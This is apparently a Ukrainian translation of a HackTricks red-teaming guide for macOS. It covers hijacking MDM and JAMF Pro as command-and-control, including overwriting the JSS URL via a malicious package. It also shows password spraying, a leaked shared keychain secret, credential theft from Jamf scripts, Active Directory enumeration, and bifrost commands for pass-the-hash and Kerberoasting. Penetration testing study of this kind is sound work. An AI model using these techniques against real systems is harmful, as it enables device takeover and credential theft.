# <span class="translation-source-anchor" id="macos-red-teaming"></span>Red teaming у macOS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="abusing-mdms"></span>Зловживання MDM

- JAMF Pro: `jamf checkJSSConnection`
- Kandji

Якщо вам вдасться **скомпрометувати облікові дані адміністратора** й отримати доступ до платформи керування, ви **потенційно зможете скомпрометувати всі комп’ютери** , поширивши на них своє шкідливе програмне забезпечення.

Для red teaming у середовищах MacOS настійно рекомендується розуміти, як працюють MDM:


{{#ref}}
macos-mdm/
{{#endref}}

### <span class="translation-source-anchor" id="using-mdm-as-a-c2"></span>Використання MDM як C2

MDM матиме дозвіл на встановлення, отримання даних або видалення профілів, встановлення програм, створення локальних облікових записів адміністратора, встановлення пароля мікропрограми, зміну ключа FileVault…

Щоб запустити власний MDM, потрібно **підписати свій CSR у постачальника**, що можна спробувати зробити за допомогою [**https://mdmcert.download/**](https://mdmcert.download/). А щоб запустити власний MDM для пристроїв Apple, можна скористатися [**MicroMDM**](https://github.com/micromdm/micromdm).

Реєстрація в MDM **не** робить сертифікат TLS сервера керування довіреним центром сертифікації автоматично й не надає ідентифікатор для підпису програм. Якщо сервер використовує приватний центр сертифікації, його кореневі та проміжні сертифікати потрібно додати до профілю реєстрації або окремого профілю довіри. Ідентифікатор клієнта, який використовується для автентифікації в MDM, — це інший сертифікат.<sup>[[7]](#references)</sup>

Завантажений профіль реєстрації в MDM (`.mobileconfig`) потрібно відкрити й затвердити в розділі **Системні параметри → Загальні → Керування пристроєм**. Саме лише розміщення профілю в `.pkg`, встановленому з правами root, або в ZIP-архіві, відкритому через Safari, не забезпечить приховану реєстрацію сучасного Mac. Див. [поведінка профілів конфігурації](../macos-auto-start-locations.md#configuration-profiles-mobileconfig).<sup>[[8]](#references)</sup>

Автоматична реєстрація пристроїв під час роботи Асистента налаштування — це окремий процес. Про інші необхідні умови див. [несанкціонована реєстрація пристрою іншої організації](macos-mdm/enrolling-devices-in-other-organisations.md).<sup>[[9]](#references)</sup>

Цю техніку використовує **агент Mythic Orthrus** .

### <span class="translation-source-anchor" id="deploying-a-package-through-a-controlled-mdm"></span>Розгортання пакета через контрольований MDM

На **контрольованому Mac із macOS 26 або новішої версії** контроль над службою MDM дає змогу створити декларацію `com.apple.configuration.package` у системній області.<sup>[[10]](#references)</sup> Пакет має бути підписаний так, щоб пристрій міг перевірити підпис, але програмі в ньому не потрібен окремий підпис Developer ID: Gatekeeper не перевіряє програми, встановлені через керування пристроями.<sup>[[11]](#references)</sup> Сам по собі довірений сертифікат TLS сервера не надає оператору приватного ключа чи права використовувати підпис, необхідних для підпису такого пакета.<sup>[[11]](#references)[[12]](#references)</sup>

Створіть тестовий пакет із підписом, обчисліть його дайджест і опублікуйте пакет та plist-файл `ManifestURL` через HTTPS. У маніфесті має бути один ресурс `software-package` із URL-адресою та SHA-256, а також унікальні значення `bundle-identifier` і `bundle-version`.<sup>[[11]](#references)</sup> Потім надішліть декларацію пакета з URL-адресою цього маніфесту та параметром `InstallBehavior.Install`, встановленим у значення `Required`; перевірте елемент стану `package.list`, щоб дізнатися, чи пакет встановлено, або переглянути помилки.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
pkgbuild --component ./Test.app --install-location /Applications --sign "Package Signing Certificate" ./Test.pkg
shasum -a 256 ./Test.pkg
```

Мінімальне оголошення про обов’язкове встановлення, надіслане через службу MDM, має такий вигляд (замініть URL-адресу та обидва UUID).<sup>[[10]](#references)</sup>

```json
{
  "Type": "com.apple.configuration.package",
  "Identifier": "11111111-1111-4111-8111-111111111111",
  "ServerToken": "22222222-2222-4222-8222-222222222222",
  "Payload": {
    "ManifestURL": "https://mdm.example.org/TestPackage.plist",
    "InstallBehavior": {"Install": "Required"}
  }
}
```

### <span class="translation-source-anchor" id="abusing-jamf-pro"></span>Зловживання JAMF PRO

JAMF може запускати **власні скрипти** (скрипти, розроблені системним адміністратором), **вбудовані корисні навантаження** (створення локального облікового запису, встановлення пароля EFI, моніторинг файлів/процесів...) і **MDM** (конфігурації пристроїв, сертифікати пристроїв...).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="jamf-self-enrolment"></span>Самостійна реєстрація в JAMF

Перейдіть на сторінку на кшталт `https://<company-name>.jamfcloud.com/enroll/`, щоб перевірити, чи ввімкнено **самостійну реєстрацію**. Якщо так, система може **запросити облікові дані для входу**.

Для виконання атаки розпиленням паролів можна скористатися скриптом [**JamfSniper.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfSniper.py).

Крім того, знайшовши дійсні облікові дані, ви зможете перебрати інші імена користувачів за допомогою такої форми:

![Зловживання JAMF PRO — самостійна реєстрація в JAMF: крім того, знайшовши дійсні облікові дані, ви зможете перебрати інші імена користувачів за допомогою такої форми](<../../images/image (107).png>)

#### <span class="translation-source-anchor" id="jamf-device-authentication"></span>Автентифікація пристрою JAMF

<figure><img src="../../images/image (167).png" alt=""><figcaption></figcaption></figure>

Бінарний файл **`jamf`** містив секрет для відкриття зв’язки ключів, який на момент виявлення був **спільним** для всіх і мав значення: **`jk23ucnq91jfu9aj`**.<sup>[[5]](#references)</sup>\
Крім того, jamf **запускається постійно** як **LaunchDaemon** у файлі **`/Library/LaunchAgents/com.jamf.management.agent.plist`**

#### <span class="translation-source-anchor" id="jamf-device-takeover"></span>Перехоплення керування пристроєм JAMF

**URL-адреса** **JSS** (сервера Jamf Software Server), яку використовуватиме **`jamf`** , міститься у **`/Library/Preferences/com.jamfsoftware.jamf.plist`**.\
Цей файл, по суті, містить URL-адресу:

```bash
plutil -convert xml1 -o - /Library/Preferences/com.jamfsoftware.jamf.plist

[...]
	<key>is_virtual_machine</key>
	<false/>
	<key>jss_url</key>
	<string>https://subdomain-company.jamfcloud.com/</string>
	<key>last_management_framework_change_id</key>
	<integer>4</integer>
[...]
```

Отже, зловмисник може підкинути шкідливий пакет (`pkg`), який під час встановлення **перезапише цей файл** і задасть **URL-адресу слухача Mythic C2 від агента Typhon** , щоб надалі зловживати JAMF як C2.

```bash
# After changing the URL you could wait for it to be reloaded or execute:
sudo jamf policy -id 0

# TODO: There is an ID, maybe it's possible to have the real jamf connection and another one to the C2
```

#### <span class="translation-source-anchor" id="jamf-impersonation"></span>Імітація JAMF

Щоб **імітувати обмін даними** між пристроєм і JMF, потрібні:

- **UUID** пристрою: `ioreg -d2 -c IOPlatformExpertDevice | awk -F" '/IOPlatformUUID/{print $(NF-1)}'`
- **Зв’язка ключів JAMF** із `/Library/Application\ Support/Jamf/JAMF.keychain`, яка містить сертифікат пристрою

Маючи цю інформацію, **створіть віртуальну машину** зі **викраденим** апаратним **UUID** і **вимкненим SIP**, скиньте **зв’язку ключів JAMF,** встановіть **хук** для **агента** Jamf і викрадіть його дані.

#### <span class="translation-source-anchor" id="secrets-stealing"></span>Викрадення секретів

<figure><img src="../../images/image (1025).png" alt=""><figcaption><p>а</p></figcaption></figure>

Також можна відстежувати розташування `/Library/Application Support/Jamf/tmp/` на наявність **власних скриптів** , які адміністратори можуть захотіти виконати через Jamf, адже їх **розміщують тут, виконують і видаляють**. Ці скрипти **можуть містити облікові дані**.

Однак **облікові дані** можуть передаватися цим скриптам як **параметри**, тож варто відстежувати `ps aux | grep -i jamf` (навіть не маючи прав root).

Скрипт [**JamfExplorer.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfExplorer.py) може відстежувати появу нових файлів і нових аргументів процесу.

### <span class="translation-source-anchor" id="macos-remote-access"></span>Віддалений доступ до macOS

А також про «особливі» **мережеві** **протоколи** **MacOS** :


{{#ref}}
../macos-security-and-privilege-escalation/macos-protocols.md
{{#endref}}

## Active Directory

Іноді ви виявите, що **комп’ютер MacOS підключено до AD**. У такому разі спробуйте **перерахувати** об’єкти Active Directory так, як ви звикли. Знайдіть **допомогу** на таких сторінках:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}


{{#ref}}
../../windows-hardening/active-directory-methodology/
{{#endref}}


{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/
{{#endref}}

Також вам може допомогти **локальний інструмент MacOS** `dscl`:

```bash
dscl "/Active Directory/[Domain]/All Domains" ls /
```

Також є інструменти для MacOS, які автоматично перераховують об’єкти AD і дають змогу працювати з Kerberos:

- [**Machound**](https://github.com/XMCyber/MacHound): MacHound — це розширення інструмента аудиту Bloodhound, яке дає змогу збирати та завантажувати зв’язки Active Directory на вузлах MacOS.<sup>[[2]](#references)</sup>
- [**Bifrost**](https://github.com/its-a-feature/bifrost): Bifrost — це проєкт Objective-C, призначений для взаємодії з API Heimdal krb5 у macOS. Мета проєкту — забезпечити краще тестування безпеки Kerberos на пристроях macOS за допомогою нативних API, не вимагаючи жодних інших фреймворків чи пакетів на цільовому пристрої.
- [**Orchard**](https://github.com/its-a-feature/Orchard): інструмент JavaScript for Automation (JXA) для перерахування об’єктів Active Directory.

### <span class="translation-source-anchor" id="domain-information"></span>Інформація про домен

```bash
echo show com.apple.opendirectoryd.ActiveDirectory | scutil
```

### <span class="translation-source-anchor" id="users"></span>Користувачі

Є три типи користувачів MacOS:

- **Локальні користувачі** — ними керує локальна служба OpenDirectory, і вони жодним чином не пов’язані з Active Directory.
- **Мережеві користувачі** — тимчасові користувачі Active Directory, яким для автентифікації потрібне підключення до сервера DC.
- **Мобільні користувачі** — користувачі Active Directory, для яких локально зберігаються резервні копії облікових даних і файлів.

Локальна інформація про користувачів і групи зберігається в каталозі _/var/db/dslocal/nodes/Default._\
Наприклад, дані про користувача _mark_ зберігаються у файлі _/var/db/dslocal/nodes/Default/users/mark.plist_ , а дані про групу _admin_ — у файлі _/var/db/dslocal/nodes/Default/groups/admin.plist_.

Окрім зв’язків HasSession і AdminTo, **MacHound додає до бази даних Bloodhound ще три нові зв’язки** :<sup>[[2]](#references)</sup>

- **CanSSH** — суб’єкт має право підключатися до вузла через SSH
- **CanVNC** — суб’єкт має право підключатися до вузла через VNC
- **CanAE** — суб’єкт має право виконувати скрипти AppleEvent на вузлі

```bash
#User enumeration
dscl . ls /Users
dscl . read /Users/[username]
dscl "/Active Directory/TEST/All Domains" ls /Users
dscl "/Active Directory/TEST/All Domains" read /Users/[username]
dscacheutil -q user

#Computer enumeration
dscl "/Active Directory/TEST/All Domains" ls /Computers
dscl "/Active Directory/TEST/All Domains" read "/Computers/[compname]$"

#Group enumeration
dscl . ls /Groups
dscl . read "/Groups/[groupname]"
dscl "/Active Directory/TEST/All Domains" ls /Groups
dscl "/Active Directory/TEST/All Domains" read "/Groups/[groupname]"

#Domain Information
dsconfigad -show
```

Більше інформації в [https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)<sup>[[3]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="computer-password"></span>Пароль Computer$

Отримати паролі за допомогою:

```bash
bifrost --action askhash --username [name] --password [password] --domain [domain]
```

Пароль **`Computer$`** можна знайти у зв’язці ключів System.

### <span class="translation-source-anchor" id="over-pass-the-hash"></span>Pass-the-Hash навпаки

Отримати TGT для конкретного користувача та служби:

```bash
bifrost --action asktgt --username [user] --domain [domain.com] \
       --hash [hash] --enctype [enctype] --keytab [/path/to/keytab]
```

Після отримання TGT його можна ін’єктувати в поточний сеанс за допомогою:

```bash
bifrost --action asktgt --username test_lab_admin \
       --hash CF59D3256B62EE655F6430B0F80701EE05A0885B8B52E9C2480154AFA62E78 \
       --enctype aes256 --domain test.lab.local
```

### Kerberoasting

```bash
bifrost --action asktgs --spn [service] --domain [domain.com] \
       --username [user] --hash [hash] --enctype [enctype]
```

Отримавши квитки служби, можна спробувати отримати доступ до спільних ресурсів на інших комп’ютерах:

```bash
smbutil view //computer.fqdn
mount -t smbfs //server/folder /local/mount/point
```

## <span class="translation-source-anchor" id="accessing-the-keychain"></span>Доступ до в’язки ключів

У зв’язці ключів, імовірно, міститься конфіденційна інформація, доступ до якої без виклику запиту може допомогти просунутися в ході вправи червоної команди:


{{#ref}}
macos-keychain.md
{{#endref}}

## <span class="translation-source-anchor" id="external-services"></span>Зовнішні служби

Red Teaming на macOS відрізняється від звичайного Red Teaming у Windows, оскільки зазвичай **macOS безпосередньо інтегрована з кількома зовнішніми платформами**. Поширена конфігурація macOS передбачає вхід на комп’ютер за допомогою **синхронізованих облікових даних OneLogin і доступ до кількох зовнішніх служб** (наприклад, GitHub, AWS тощо) через OneLogin.

## <span class="translation-source-anchor" id="misc-red-team-techniques"></span>Інші методи Red Teaming

### Safari

Коли файл завантажується в Safari, якщо це «безпечний» файл, він **відкривається автоматично**. Наприклад, якщо ви **завантажите ZIP-архів**, його буде автоматично розпаковано:<sup>[[1]](#references)</sup>

<figure><img src="../../images/image (226).png" alt=""><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Gone Apple Pickin': Red Teaming MacOS Environments in 2021 — Седрік Оуенс (DEF CON 29)](https://www.youtube.com/watch?v=IiMladUbL6E)
- [2] [Представляємо MacHound: рішення для атак на Active Directory у macOS](https://medium.com/xm-cyber/introducing-machound-a-solution-to-macos-active-directory-based-attacks-2a425f0a22b6)
- [3] [its-a-feature — команди переліку домену (аналоги dscl / net / ldapsearch)](https://gist.github.com/its-a-feature/1a34f597fb30985a2742bb16116e74e0)
- [4] [Переходьте на темний бік — у нас є Apple: як перетворити керування macOS на зловмисне](https://www.youtube.com/watch?v=pOQOh07eMxY)
- [5] [OBTS v3.0: «Погляд зловмисника на конфігурації Jamf» — Люк Робертс / Калум Голл](https://www.youtube.com/watch?v=ju1IYWUv4ZA)
- [6] [Виявлення Active Directory за допомогою Mac — its-a-feature](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)
- [7] [Apple — керування сертифікатами для служб керування пристроями та пристроїв](https://developer.apple.com/documentation/devicemanagement/managing-certificates-for-device-management-services-and-devices)
- [8] [Apple — Використання профілів конфігурації на Mac](https://support.apple.com/en-gb/guide/mac-help/mh35561/mac)
- [9] [Apple — Розгортання профілів реєстрації керування пристроями](https://developer.apple.com/documentation/devicemanagement/deploying-device-management-enrollment-profiles)
- [10] [Apple — Оголошення пакета](https://developer.apple.com/documentation/devicemanagement/package)
- [11] [Apple — Інсталяція пакетів](https://developer.apple.com/documentation/devicemanagement/installing-packages)
- [12] [Apple — Ідентифікаційні дані](https://developer.apple.com/documentation/security/identities)
{{#include ../../banners/hacktricks-training.md}}
